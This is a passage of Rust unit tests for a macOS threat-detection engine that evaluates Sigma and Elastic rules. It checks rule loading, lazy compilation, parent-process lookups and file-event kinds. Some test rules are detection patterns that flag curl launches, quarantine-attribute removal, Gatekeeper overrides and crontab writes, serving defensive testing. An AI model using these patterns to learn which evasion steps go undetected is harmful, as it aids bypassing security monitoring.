            &ELASTIC,
            &[(
                "parent_args.yml",
                translated(
                    "  s1: {\"process.name\": [\"curl\"]}\n  \
                     s2: {\"process.parent.command_line|contains\": [\"secret\"]}\n  \
                     condition: s1 and not s2\n",
                    CATEGORY,
                    "",
                ),
            )],
        );
        let make_readable = |image: &str| {
            let mut s = start(image, &["x"], "/bin/zsh");
            let p = s.parent_seen.as_deref_mut().unwrap();
            p.found = crate::parents::Found::OwnStart;
            p.cause = None;
            p.args = None;
            p.at = Some(crate::parents::LinePlace {
                file: "f".into(),
                inode: 7,
                offset: 0,
            });
            s
        };
        // 1. Readable and asked rule reads parent args -> loader runs and loaded args exclude it.
        let mut s = make_readable("/usr/bin/curl");
        let mut calls = 0;
        let judged = elastic
            .judge_start(&mut s, |s| -> Result<(), ()> {
                calls += 1;
                s.parent_seen.as_deref_mut().unwrap().args =
                    Some(vec!["zsh".into(), "secret".into()]);
                Ok(())
            })
            .unwrap();
        assert_eq!(calls, 1);
        assert!(judged.matched.is_empty());
        assert!(judged.not_judged.is_empty());

        // 2. Readable, but no asked rule reads parent args -> loader is not called.
        let mut ls = make_readable("/bin/ls");
        let mut calls = 0;
        let judged = elastic
            .judge_start(&mut ls, |_| -> Result<(), ()> {
                calls += 1;
                Ok(())
            })
            .unwrap();
        assert_eq!(calls, 0);
        assert!(judged.matched.is_empty());

        // The regex gives the prefilter no text. Both starts ask the rule, but
        // only curl needs the parent's signer before the rule can answer.
        let signer = Rules::load_as(
            &ELASTIC,
            &[(
                "parent_signer.yml",
                translated(
                    "  s1: {\"process.name|re\": [\"^curl$\"]}\n  \
                     s2: {\"process.parent.code_signature.signing_id|cased\": [\"com.example.tool\"]}\n  \
                     condition: s1 and s2\n",
                    CATEGORY,
                    "",
                ),
            )],
        );
        let listed = signer.message(None);
        assert!(!listed.evaluated[0].reads_parent_args);
        assert!(listed.evaluated[0].reads_parent_signer);
        for (image, expected) in [("/bin/ls", 0), ("/usr/bin/curl", 1)] {
            let mut calls = 0;
            let mut s = make_readable(image);
            assert!(signer.wants_parent_args(&s));
            let judged = signer
                .judge_start(&mut s, |s| -> Result<(), ()> {
                    calls += 1;
                    let p = s.parent_seen.as_mut().unwrap();
                    p.args = Some(vec![]);
                    p.signer = Some(crate::event_log::parent::Signer {
                        signing_id: Some("com.example.tool".into()),
                        team_id: None,
                        platform_binary: None,
                        codesigning_flags: None,
                    });
                    Ok(())
                })
                .unwrap();
            assert_eq!((calls, judged.matched.len()), (expected, expected));
            assert!(judged.not_judged.is_empty());
        }

        // 3. Not readable (`AtFork`), even when rule matches prefilter -> loader is not called.
        let mut at_fork = start("/usr/bin/curl", &["curl"], "/bin/zsh");
        let mut calls = 0;
        let judged = elastic
            .judge_start(&mut at_fork, |_| -> Result<(), ()> {
                calls += 1;
                Ok(())
            })
            .unwrap();
        assert_eq!(calls, 0);
        assert_eq!(judged.not_judged.len(), 1);

        // 4. Rule set without any parent-args rule -> loader is not called even when readable.
        let sigma_only = Rules::load(&[(
            "invented/curl.yml",
            invented("    sel:\n        Image|endswith: '/curl'\n    condition: sel\n"),
        )]);
        let mut s = make_readable("/usr/bin/curl");
        let mut calls = 0;
        let judged = sigma_only
            .judge_start(&mut s, |_| -> Result<(), ()> {
                calls += 1;
                Ok(())
            })
            .unwrap();
        assert_eq!(calls, 0);
        assert_eq!(judged.matched.len(), 1);
    }

    #[test]
    fn glob_matches_in_linear_time_including_utf8_and_repeated_wildcards() {
        for (pattern, name, expected) in [
            ("", "", true),
            ("", "a", false),
            ("sel", "sel", true),
            ("sel", "sel2", false),
            ("*", "", true),
            ("**", "", true),
            ("a*a", "a", false),
            ("a*a", "aa", true),
            ("a*b", "axxb", true),
            ("*a*a*", "xxa", false),
            ("*a*a*", "xxaa", true),
            ("a*b*c*d", "axbyczd", true),
            ("a*b*c*d", "axbycz", false),
            ("α*β*γ", "α😀β🚀γ", true),
            ("α*β*γ", "α😀β", false),
            ("*é*", "café", true),
        ] {
            assert_eq!(glob(pattern, name), expected, "{pattern:?} vs {name:?}");
        }
        // Repeated wildcards on a non-matching input finish immediately in linear time.
        let text = "a".repeat(120);
        let tail_miss = format!("{}b", "*a".repeat(60));
        let middle_miss = format!("a{}c*a", "*a".repeat(60));
        assert!(!glob(&tail_miss, &text));
        assert!(!glob(&middle_miss, &text));
    }

    /// Because shipped rules compile their evaluator lazily, this test verifies that every
    /// shipped rule and sequence step parses into a `sigma_rust::Rule`, and that non-evaluated
    /// entries and sequence heads hold no evaluator.
    #[test]
    fn every_shipped_rule_and_step_compiles_for_the_evaluator() {
        let rules = Rules::shipped();
        let mut evaluable = 0;
        for l in rules.rules.iter().chain(&rules.steps) {
            if !matches!(l.placement, Placement::NotEvaluated(_)) && l.sequence.is_none() {
                assert!(
                    l.rule.as_ref().is_some(),
                    "{}: shipped rule failed to compile for the evaluator",
                    l.file
                );
                evaluable += 1;
            } else {
                assert!(l.rule.as_ref().is_none(), "{}", l.file);
            }
        }
        assert!(evaluable > 200, "{evaluable}");
        for (file, text) in SOURCES.iter().flat_map(|s| s.files) {
            let docs: Vec<&str> = text
                .split("\n---\n")
                .filter(|d| !d.trim().is_empty())
                .collect();
            let rule_docs = if docs.len() > 1 {
                &docs[..docs.len() - 1]
            } else {
                &docs[..]
            };
            for doc in rule_docs {
                serde_norway::from_str::<sigma_rust::Rule>(doc)
                    .unwrap_or_else(|e| panic!("{file}: {e}"));
            }
        }
    }

    /// Reading rule metadata compiles no `sigma_rust::Rule` evaluators and builds no prefilter
    /// automata. Evaluating one quiet start compiles only the rules whose prefilter matched it.
    #[test]
    fn shipped_rules_compile_no_evaluator_until_asked() {
        let rules = Rules::of(&SOURCES);
        let _ = rules.groups();
        let _ = rules.sources_said();
        assert!(rules.evaluated(Kind::Process) > 0);
        assert!(rules.evaluated(Kind::File) > 0);
        assert!(rules.by_name(&format!("sigma:{BINARY_PADDING}")).is_some());

        let compiled = || {
            rules
                .rules
                .iter()
                .chain(&rules.steps)
                .filter(|l| l.rule.is_compiled())
                .count()
        };
        assert_eq!(compiled(), 0);
        assert!(rules.layouts.iter().all(|l| l.texts.get().is_none()));

        let quiet = start("/usr/bin/true", &["true"], "/bin/zsh");
        let _ = rules.judge(&quiet);
        let asked = asked_of(&rules, &quiet).len();
        assert_eq!(compiled(), asked);
        assert!(asked < 25, "expected narrow subset, got {asked}");
    }

    #[test]
    fn shipped_file_rules_judge_only_the_file_kinds_they_name() {
        let shipped = Rules::shipped();
        // Every shipped evaluated file rule or step names at least one file kind. SigmaHQ's rules
        // read only create and rename; only rules that name a rare kind in `elastic.kinds` hold
        // its bit.
        let rare = crate::events::FILE_DELETEEXTATTR | crate::events::FILE_GATEKEEPER_OVERRIDE;
        let mut with_deleteextattr = 0;
        let mut with_gatekeeper = 0;
        for l in shipped.rules.iter().chain(&shipped.steps) {
            if l.kind == Some(Kind::File) && !matches!(l.placement, Placement::NotEvaluated(_)) {
                assert_ne!(l.file_kinds, 0, "{}", l.file);
                if std::ptr::eq(l.source, &SIGMAHQ) {
                    assert_eq!(
                        l.file_kinds,
                        crate::events::FILE_CREATE_RENAME,
                        "{}",
                        l.file
                    );
                }
            }
        }
        for l in &shipped.rules {
            if l.kind == Some(Kind::File) && !matches!(l.placement, Placement::NotEvaluated(_)) {
                if l.file_kinds & crate::events::FILE_DELETEEXTATTR != 0 {
                    with_deleteextattr += 1;
                }
                if l.file_kinds & crate::events::FILE_GATEKEEPER_OVERRIDE != 0 {
                    with_gatekeeper += 1;
                }
            }
        }
        // The TextEdit rule, Quarantine Attrib Removed by Unsigned or Untrusted Process, and
        // sixteen rules that also match deleteextattr; and the Gatekeeper Override rule alone for
        // gatekeeper_user_override.
        assert_eq!(with_deleteextattr, 18);
        assert_eq!(with_gatekeeper, 1);

        // A rule that does not name a rare kind is never asked or matched on it: paths that match
        // SigmaHQ's create/rename rules do not match them on deleteextattr or
        // gatekeeper_user_override.
        for (action, path, attr) in [
            (
                "deleteextattr",
                "/private/tmp/6202033",
                Some("com.apple.quarantine"),
            ),
            (
                "deleteextattr",
                "/etc/emond.d/rules/a.plist",
                Some("com.apple.quarantine"),
            ),
            (
                "gatekeeper_user_override",
                "/etc/emond.d/rules/a.plist",
                None,
            ),
        ] {
            let ev = crate::events::FileEvent {
                timestamp: "2026-10-04T00:00:00Z".into(),
                action,
                path: path.into(),
                source: None,
                connection: None,
                attribute: attr.map(String::from),
                launch_item: None,
                ssh_sign_in: None,
                executable: "/usr/local/bin/node".into(),
                signing_id: None,
                team_id: None,
                platform_binary: Some(false),
                codesigning_flags: Some(0),
                instigator: crate::events::Identity::default(),
                kept: crate::events::IDENTITY | crate::events::SIGNATURE,
            };
            assert!(
                shipped
                    .rules
                    .iter()
                    .chain(&shipped.steps)
                    .filter(|l| l.file_kinds & rare == 0)
                    .all(|l| !l.asked_about(Subject::File(&ev))),
                "create/rename-only rule asked about {action} on {path}"
            );
            assert!(
                (shipped.judge(&ev).matched.iter()).all(|m| shipped
                    .by_name(&m.meta.name)
                    .unwrap()
                    .file_kinds
                    & rare
                    != 0),
                "a create/rename-only rule matched {action} on {path}"
            );
        }

        // Invented rules naming `deleteextattr` and `gatekeeper_user_override` in `elastic.kinds`
        // are asked and judged ONLY on their own kind.
        let rec = |kind: &str| {
            testing::record_of(&ELASTIC, "\"high\"", "").replace(
                "\"kinds\": [\"create\", \"rename\"]",
                &format!("\"kinds\": [\"{kind}\"]"),
            )
        };
        let del_rule = format!(
            "title: Invented DeleteExtAttr\nid: 00000000-0000-4000-8000-000000000011\n\
             status: test\nlevel: high\n\
             logsource: {{\"product\": \"macos\", \"category\": \"file_event\"}}\n\
             detection:\n  s1: {{\"file.path|cased\": [\"/Users/example/tool.dmg\"]}}\n  condition: s1\n{}",
            rec("deleteextattr")
        );
        let gk_rule = format!(
            "title: Invented Gatekeeper Override\nid: 00000000-0000-4000-8000-000000000012\n\
             status: test\nlevel: high\n\
             logsource: {{\"product\": \"macos\", \"category\": \"file_event\"}}\n\
             detection:\n  s1: {{\"file.path|cased\": [\"/Users/example/tool.dmg\"]}}\n  condition: s1\n{}",
            rec("gatekeeper_user_override")
        );
        let del_rule: &'static str = Box::leak(del_rule.into_boxed_str());
        let gk_rule: &'static str = Box::leak(gk_rule.into_boxed_str());
        let rules = Rules::load_as(&ELASTIC, &[("del.yml", del_rule), ("gk.yml", gk_rule)]);
        assert_eq!(rules.rules[0].file_kinds, crate::events::FILE_DELETEEXTATTR);
        assert_eq!(
            rules.rules[1].file_kinds,
            crate::events::FILE_GATEKEEPER_OVERRIDE
        );

        let ev_of = |action: &'static str| crate::events::FileEvent {
            timestamp: "2026-10-04T00:00:00Z".into(),
            action,
            path: "/Users/example/tool.dmg".into(),
            source: None,
            connection: None,
            attribute: (action == "deleteextattr").then(|| "com.apple.quarantine".into()),
            launch_item: None,
            ssh_sign_in: None,
            executable: "/usr/bin/xattr".into(),
            signing_id: None,
            team_id: None,
            platform_binary: None,
            codesigning_flags: None,
            instigator: crate::events::Identity::default(),
            kept: 0,
        };

        let create_ev = ev_of("create");
        let rename_ev = ev_of("rename");
        let del_ev = ev_of("deleteextattr");
        let gk_ev = ev_of("gatekeeper_user_override");
        assert!(rules.judge(&create_ev).matched.is_empty());
        assert!(rules.judge(&rename_ev).matched.is_empty());

        let del_hits = rules.judge(&del_ev);
        assert_eq!(del_hits.matched.len(), 1);
        assert_eq!(
            del_hits.matched[0].meta.id,
            "00000000-0000-4000-8000-000000000011"
        );
        assert!(rules.rules[0].asked_about(Subject::File(&del_ev)));
        assert!(!rules.rules[0].asked_about(Subject::File(&gk_ev)));

        let gk_hits = rules.judge(&gk_ev);
        assert_eq!(gk_hits.matched.len(), 1);
        assert_eq!(
            gk_hits.matched[0].meta.id,
            "00000000-0000-4000-8000-000000000012"
        );
        assert!(rules.rules[1].asked_about(Subject::File(&gk_ev)));
        assert!(!rules.rules[1].asked_about(Subject::File(&del_ev)));

        // Duplicate kinds in a rule's `kinds` list or across two steps of a sequence keep the bit.
        let dup_rec = testing::record_of(&ELASTIC, "\"high\"", "").replace(
            "\"kinds\": [\"create\", \"rename\"]",
            "\"kinds\": [\"deleteextattr\", \"deleteextattr\"]",
        );
        let dup_rule: &'static str = Box::leak(
            format!(
                "title: Invented Dup\nid: 00000000-0000-4000-8000-000000000013\n\
                 status: test\nlevel: high\n\
                 logsource: {{\"product\": \"macos\", \"category\": \"file_event\"}}\n\
                 detection:\n  s1: {{\"file.path|cased\": [\"/Users/example/tool.dmg\"]}}\n  condition: s1\n{dup_rec}"
            )
            .into_boxed_str(),
        );
        let dup = Rules::load_as(&ELASTIC, &[("dup.yml", dup_rule)]);
        assert_eq!(dup.rules[0].file_kinds, crate::events::FILE_DELETEEXTATTR);

        let two_file_steps =
            crate::sequences::tests::invented(&[crate::sequences::tests::rule_file(
                "f2",
                &["f:a.txt", "f:b.txt"],
                &["host.id"],
                "9s",
            )]);
        assert_eq!(
            two_file_steps.rules[0].file_kinds,
            crate::events::FILE_CREATE_RENAME
        );
    }

    #[test]
    fn a_translated_file_rule_with_empty_unknown_or_non_string_kinds_is_not_evaluated_and_never_counted_as_watching()
     {
        let translated_file = |id: &str, kinds_json: &str| -> &'static str {
            let rec = testing::record_of(&ELASTIC, "\"high\"", "").replace(
                "\"kinds\": [\"create\", \"rename\"]",
                &format!("\"kinds\": {kinds_json}"),
            );
            let text = format!(
                "title: Invented {id}\nid: {id}\nstatus: test\nlevel: high\n\
                 tags: [\"attack.t1553.001\"]\n\
                 logsource: {{\"product\": \"macos\", \"category\": \"file_event\"}}\n\
                 detection:\n  s1: {{\"file.path|cased\": [\"/Users/example/a\"]}}\n  condition: s1\n{rec}"
            );
            Box::leak(text.into_boxed_str())
        };
        let sigma_no_kinds: &'static str = "title: Invented Sigma File\nid: 00000000-0000-4000-8000-000000000025\n\
             status: test\nlevel: high\ntags:\n  - attack.t1553.001\n\
             logsource:\n  product: macos\n  category: file_event\n\
             detection:\n  s1:\n    TargetFilename: '/Users/example/a'\n  condition: s1\n";

        let running_all = || crate::events::Level {
            forks: crate::events::KindCollected {
                collected: true,
                why: None,
            },
            state: crate::events::RUNNING.to_string(),
            read_at: 1,
            stored: (crate::events::RUNNING.to_string(), 1),
            written: None,
            said_by: None,
            said: None,
            reason: None,
            version: None,
            since_check: crate::events::Tally::default(),
            last_day: crate::events::Tally::default(),
            matches_last_day: BTreeMap::new(),
            matches_last_week: BTreeMap::new(),
            starts_by_hour: crate::events::Series::default(),
            starts_by_minute: crate::events::Series::default(),
            events_by_hour: crate::events::Series::default(),
            events_by_minute: crate::events::Series::default(),
            files: crate::events::Files::with_collected(true),
            arrivals: crate::events::Arrivals::from([crate::events::Arrival::Kept(Some(1)); 5]),
            cap: None,
            silent_after: crate::events::SILENT_AFTER,
        };
        let level = running_all();
        let ev_of = |action: &'static str| crate::events::FileEvent {
            timestamp: "2026-10-04T00:00:00Z".into(),
            action,
            path: "/Users/example/a".into(),
            source: None,
            attribute: (action == "deleteextattr").then(|| "com.apple.quarantine".into()),
            executable: "/usr/bin/xattr".into(),
            ..crate::events::FileEvent::default()
        };

        // 1. Translated file rules with empty, unknown, non-list, or non-string `kinds` are not
        //    evaluated, carry their reason in `said_text`, are never counted in status or
        //    techniques, and never match any event.
        for (file, kinds_json, expected_said) in [
            ("empty.yml", "[]", "the translation's `kinds` is empty"),
            (
                "unknown.yml",
                "[\"create\", \"open\"]",
                "the translation's `kinds` names a kind this build does not know: open",
            ),
            (
                "not_list.yml",
                "\"create\"",
                "the translation's `kinds` is not a list of strings",
            ),
            (
                "null_kinds.yml",
                "null",
                "the translation's `kinds` is not a list of strings",
            ),
            (
                "non_string.yml",
                "[\"create\", 7]",
                "the translation's `kinds` is not a list of strings",
            ),
        ] {
            let rules = Rules::load_as(
                &ELASTIC,
                &[(
                    file,
                    translated_file("00000000-0000-4000-8000-000000000021", kinds_json),
                )],
            );
            let msg = rules.message(None);
            assert!(msg.evaluated.is_empty(), "{file}: {:?}", msg.evaluated);
            assert_eq!(msg.not_evaluated.len(), 1, "{file}");
            assert_eq!(
                msg.not_evaluated[0].reason,
                Some(v1::UnevaluatedReason::NotParsed as i32),
                "{file}"
            );
            assert_eq!(
                msg.not_evaluated[0].said_text.as_deref(),
                Some(expected_said),
                "{file}"
            );
            let now = crate::status::rules_now_of(&rules, Some(&level), true);
            assert_eq!(
                (
                    now.evaluated,
                    now.not_evaluated,
                    now.file_rules,
                    now.watching_rules,
                    now.watching_file_rules,
                ),
                (0, 1, 0, Some(0), Some(0)),
                "{file}"
            );
            assert!(now.not_watching.is_empty(), "{file}");
            assert!(crate::happens::drawn(&msg, &now).is_empty(), "{file}");
            assert!(rules.judge(&ev_of("create")).matched.is_empty(), "{file}");
            assert!(
                rules.judge(&ev_of("deleteextattr")).matched.is_empty(),
                "{file}"
            );
        }

        // 2. A sequence rule whose file step has bad `kinds` is also not evaluated.
        let bad_seq =
            crate::sequences::tests::rule_file("bad-kinds", &["f:a.txt", "b"], &["host.id"], "9s")
                .replace(
                    "\"kinds\": [\"create\", \"rename\"]",
                    "\"kinds\": [\"open\"]",
                );
        let bad_seq_rules = Rules::load_as(
            &ELASTIC,
            &[("bad_seq.yml", Box::leak(bad_seq.into_boxed_str()))],
        );
        assert!(matches!(
            &bad_seq_rules.rules[0].placement,
            Placement::NotEvaluated(Reason::NotParsed(said)) if said.contains("open")
        ));
        assert!(bad_seq_rules.steps.is_empty());

        // 3. A translated rule with only known kinds is evaluated and counted as watching.
        let known = Rules::load_as(
            &ELASTIC,
            &[(
                "known.yml",
                translated_file(
                    "00000000-0000-4000-8000-000000000024",
                    "[\"deleteextattr\"]",
                ),
            )],
        );
        let msg = known.message(None);
        assert_eq!(msg.evaluated.len(), 1);
        assert!(msg.not_evaluated.is_empty());
        assert_eq!(known.rules[0].file_kinds, crate::events::FILE_DELETEEXTATTR);
        let now = crate::status::rules_now_of(&known, Some(&level), true);
        assert_eq!(
            (
                now.evaluated,
                now.not_evaluated,
                now.file_rules,
                now.watching_rules,
                now.watching_file_rules,
            ),
            (1, 0, 1, Some(1), Some(1))
        );
        assert!(
            crate::happens::drawn(&msg, &now)
                .iter()
                .all(|d| d.watching && d.rule.techniques_text == ["T1553.001"])
        );
        assert_eq!(known.judge(&ev_of("deleteextattr")).matched.len(), 1);
        assert!(known.judge(&ev_of("create")).matched.is_empty());

        // 4. A file rule with no `kinds` key keeps the default of `create` and `rename`.
        let no_kinds = Rules::load_as(&SIGMAHQ, &[("sigma_file.yml", sigma_no_kinds)]);
        let msg = no_kinds.message(None);
        assert_eq!(msg.evaluated.len(), 1);
        assert!(msg.not_evaluated.is_empty());
        assert_eq!(
            no_kinds.rules[0].file_kinds,
            crate::events::FILE_CREATE_RENAME
        );
        let now = crate::status::rules_now_of(&no_kinds, Some(&level), true);
        assert_eq!(
            (
                now.evaluated,
                now.not_evaluated,
                now.file_rules,
                now.watching_rules,
                now.watching_file_rules,
            ),
            (1, 0, 1, Some(1), Some(1))
        );
        assert_eq!(no_kinds.judge(&ev_of("create")).matched.len(), 1);
        assert_eq!(no_kinds.judge(&ev_of("rename")).matched.len(), 1);
        assert!(no_kinds.judge(&ev_of("deleteextattr")).matched.is_empty());
    }

    #[test]
    fn a_rule_published_in_sigma_reads_the_one_kind_its_service_names_and_none_it_does_not_know() {
        let rule = |service: &str| -> &'static str {
            let text = format!(
                "title: Invented\nid: 00000000-0000-4000-8000-0000000000b1\nstatus: test\n\
                 level: high\nlogsource:\n    product: macos\n    category: file_event\n{service}\
                 detection:\n    s:\n        TargetFilename|startswith: '/'\n    condition: s\n"
            );
            Box::leak(text.into_boxed_str())
        };
        let kinds = |service: &str| {
            let rules = Rules::load_as(&IMMUNITY, &[("invented.yml", rule(service))]);
            let l = &rules.rules[0];
            (l.placement == Placement::Evaluated).then_some(l.file_kinds)
        };
        assert_eq!(kinds(""), Some(crate::events::FILE_CREATE_RENAME));
        assert_eq!(
            kinds("    service: btm_launch_item_add\n"),
            Some(crate::events::FILE_LAUNCH_ITEM)
        );
        assert_eq!(
            kinds("    service: openssh_login\n"),
            Some(crate::events::FILE_SSH_SIGN_IN)
        );
        assert_eq!(kinds("    service: open\n"), None);
        assert_eq!(kinds("    service: [create]\n"), None);
    }

    #[test]
    fn gatekeeper_override_rule_matches_each_named_place_raises_high_and_is_silent_elsewhere_or_on_other_kinds()
     {
        const GATEKEEPER_RULE: &str = "8154d01d-04d1-4695-bcbb-95a1bb606355";
        let rules = Rules::shipped();
        let make = |action: &'static str, path: &str| FileEvent {
            timestamp: "2026-10-04T00:00:00Z".into(),
            action,
            path: path.into(),
            source: (action == "rename").then(|| "/Users/example/old".into()),
            attribute: (action == "deleteextattr").then(|| "com.apple.quarantine".into()),
            executable: "/usr/sbin/spctl".into(),
            signing_id: Some("com.apple.spctl".into()),
            kept: crate::events::ALL_KEPT,
            ..FileEvent::default()
        };

        // Every kind of place the rule names matches on gatekeeper_user_override and raises high.
        let matching_places = [
            "/Volumes/Example/App.app/Contents/MacOS/App",
            "/Users/example/Applications/Example.app/Contents/MacOS/Example",
            "/Applications/Example.app/Contents/MacOS/Example",
            "/tmp/example-tool",
            "/private/tmp/example-tool",
            "/var/tmp/example-tool",
            "/private/var/tmp/example-tool",
            "/Users/Shared/Example.app/Contents/MacOS/Example",
            "/Users/example/Downloads/Example.app/Contents/MacOS/Example",
            "/Users/example/Desktop/Example.app/Contents/MacOS/Example",
            "/Users/example/Documents/Example.app/Contents/MacOS/Example",
        ];
        for path in matching_places {
            let hits = rules.evaluate(&make("gatekeeper_user_override", path));
            let hit = hits
                .iter()
                .find(|m| m.meta.id == GATEKEEPER_RULE)
                .unwrap_or_else(|| panic!("expected Gatekeeper rule match on {path}"));
            assert_eq!(hit.meta.level, Some(Level::High));
            assert!(hit.meta.raises());
        }

        // Files outside those places stay silent.
        for elsewhere in [
            "/opt/example/tool",
            "/Users/example/Library/Application Support/Example/tool",
        ] {
            assert!(
                !fires(
                    rules,
                    GATEKEEPER_RULE,
                    &make("gatekeeper_user_override", elsewhere)
                ),
                "unexpected match on {elsewhere}"
            );
        }

        // The same matching path on create, rename and deleteextattr stays silent for this rule.
        let app = "/Applications/Example.app/Contents/MacOS/Example";
        for other in ["create", "rename", "deleteextattr"] {
            assert!(
                !fires(rules, GATEKEEPER_RULE, &make(other, app)),
                "unexpected match on {other}"
            );
        }
    }

    #[test]
    fn textedit_quarantine_rule_matches_deleteextattr_by_textedit_and_is_silent_for_other_processes_or_create()
     {
        const TEXTEDIT_RULE: &str = "0c33446f-8d07-41c3-805f-885df2bc60ed";
        let rules = Rules::shipped();
        let make = |action: &'static str, executable: &str| FileEvent {
            timestamp: "2026-10-04T00:00:00Z".into(),
            action,
            path: "/Users/example/Documents/notes.txt".into(),
            attribute: (action == "deleteextattr").then(|| "com.apple.quarantine".into()),
            executable: executable.into(),
            kept: crate::events::ALL_KEPT,
            ..FileEvent::default()
        };

        let textedit = "/System/Applications/TextEdit.app/Contents/MacOS/TextEdit";
        let hits = rules.evaluate(&make("deleteextattr", textedit));
        let hit = hits
            .iter()
            .find(|m| m.meta.id == TEXTEDIT_RULE)
            .expect("expected TextEdit rule match on deleteextattr");
        assert_eq!(hit.meta.level, None);
        assert!(!hit.meta.raises());

        assert!(!fires(
            rules,
            TEXTEDIT_RULE,
            &make("deleteextattr", "/usr/bin/xattr")
        ));
        assert!(!fires(rules, TEXTEDIT_RULE, &make("create", textedit)));
        assert!(!fires(rules, TEXTEDIT_RULE, &make("rename", textedit)));
        assert!(!fires(
            rules,
            TEXTEDIT_RULE,
            &make("gatekeeper_user_override", textedit)
        ));
    }

    #[test]
    fn crontab_rule_now_matches_deleteextattr_like_create_and_not_gatekeeper_user_override() {
        const CRONTAB_RULE: &str = "530178da-92ea-43ce-94c2-8877a826783d";
        let rules = Rules::shipped();
        let make = |action: &'static str, executable: &str| FileEvent {
            timestamp: "2026-10-04T00:00:00Z".into(),
            action,
            path: "/private/var/at/tabs/example".into(),
            attribute: (action == "deleteextattr").then(|| "com.apple.quarantine".into()),
            executable: executable.into(),
            kept: crate::events::ALL_KEPT,
            ..FileEvent::default()
        };

        assert!(fires(
            rules,
            CRONTAB_RULE,
            &make("create", "/usr/bin/python3")
        ));
        assert!(fires(
            rules,
            CRONTAB_RULE,
            &make("deleteextattr", "/usr/bin/python3")
        ));
        assert!(!fires(
            rules,
            CRONTAB_RULE,
            &make("deleteextattr", "/usr/bin/crontab")
        ));
        assert!(!fires(
            rules,
            CRONTAB_RULE,
            &make("gatekeeper_user_override", "/usr/bin/python3")
        ));
    }

    #[test]
    fn gatekeeper_override_gives_no_event_type_outcome_or_process_fields_and_deleteextattr_gives_change_action_and_process()
     {
        let layout = Layout::new(&ECS);
        let values = |ev: &FileEvent| -> BTreeMap<String, Option<String>> {
            let forms = layout.forms(Subject::File(ev));
            assert_eq!(forms.len(), 1);
            layout
                .names(Kind::File)
                .iter()
                .zip(&forms[0][layout.at[1]..])
                .map(|(k, v)| (k.clone(), v.clone()))
                .collect()
        };
        let del = FileEvent {
            timestamp: "2026-10-04T00:00:00Z".into(),
            action: "deleteextattr",
            path: "/Users/example/Documents/report.pdf".into(),
            attribute: Some("com.apple.quarantine".into()),
            executable: "/System/Applications/TextEdit.app/Contents/MacOS/TextEdit".into(),
            signing_id: Some("com.apple.TextEdit".into()),
            kept: crate::events::ALL_KEPT,
            ..FileEvent::default()
        };
        let del_fields = values(&del);
        assert_eq!(del_fields["event.type"].as_deref(), Some("change"));
        assert_eq!(
            del_fields["event.action"].as_deref(),
            Some("extended_attributes_delete")
        );
        assert_eq!(del_fields["event.outcome"].as_deref(), Some("success"));
        assert_eq!(
            del_fields["file.path"].as_deref(),
            Some("/Users/example/Documents/report.pdf")
        );
        assert_eq!(del_fields["file.name"].as_deref(), Some("report.pdf"));
        assert_eq!(del_fields["file.extension"].as_deref(), Some("pdf"));
        assert_eq!(
            del_fields["process.executable"].as_deref(),
            Some("/System/Applications/TextEdit.app/Contents/MacOS/TextEdit")
        );
        assert_eq!(del_fields["process.name"].as_deref(), Some("TextEdit"));
        assert_eq!(
            del_fields["process.code_signature.signing_id"].as_deref(),
            Some("com.apple.TextEdit")
        );

        let gk = FileEvent {
            timestamp: "2026-10-04T00:00:00Z".into(),
            action: "gatekeeper_user_override",
            path: "/Applications/Example.app/Contents/MacOS/Example".into(),
            executable: "/usr/sbin/spctl".into(),
            signing_id: Some("com.apple.spctl".into()),
            kept: crate::events::ALL_KEPT,
            ..FileEvent::default()
        };
        let gk_fields = values(&gk);
        assert_eq!(gk_fields["event.type"], None);
        assert_eq!(
            gk_fields["event.action"].as_deref(),
            Some("gatekeeper_override")
        );
        assert_eq!(gk_fields["event.outcome"], None);
        assert_eq!(
            gk_fields["file.path"].as_deref(),
            Some("/Applications/Example.app/Contents/MacOS/Example")
        );
        assert_eq!(gk_fields["file.name"].as_deref(), Some("Example"));
        assert_eq!(gk_fields["file.extension"], None);
        assert_eq!(gk_fields["process.executable"], None);
        assert_eq!(gk_fields["process.name"], None);
        assert_eq!(gk_fields["process.code_signature.signing_id"], None);

        // Rules reading any of the absent fields on a Gatekeeper override are never judged true,
        // while a rule reading event.action matches `gatekeeper_override`.
        let gk_rule = |id: &str, detection: &str| -> &'static str {
            let rec = testing::record_of(&ELASTIC, "\"high\"", "").replace(
                "\"kinds\": [\"create\", \"rename\"]",
                "\"kinds\": [\"gatekeeper_user_override\"]",
            );
            Box::leak(
                format!(
                    "title: Invented {id}\nid: {id}\nstatus: test\nlevel: high\n\
                     logsource: {{\"product\": \"macos\", \"category\": \"file_event\"}}\n\
                     detection:\n  s1: {{{detection}}}\n  condition: s1\n{rec}"
                )
                .into_boxed_str(),
            )
        };
        for (idx, detection) in [
            "\"event.type|exists\": true",
            "\"event.outcome|exists\": true",
            "\"process.executable|exists\": true",
            "\"process.name|exists\": true",
            "\"process.code_signature.signing_id|exists\": true",
        ]
        .into_iter()
        .enumerate()
        {
            let id = format!("00000000-0000-4000-8000-00000000003{idx}");
            let r = Rules::load_as(&ELASTIC, &[("gk.yml", gk_rule(&id, detection))]);
            assert!(
                r.evaluate(&gk).is_empty(),
                "expected {detection} not to match on gatekeeper_user_override"
            );
        }
        let action_rule = Rules::load_as(
            &ELASTIC,
            &[(
                "gk_action.yml",
                gk_rule(
                    "00000000-0000-4000-8000-000000000039",
                    "\"event.action|cased\": [\"gatekeeper_override\"]",
                ),
            )],
        );
        assert_eq!(action_rule.evaluate(&gk).len(), 1);
    }
}
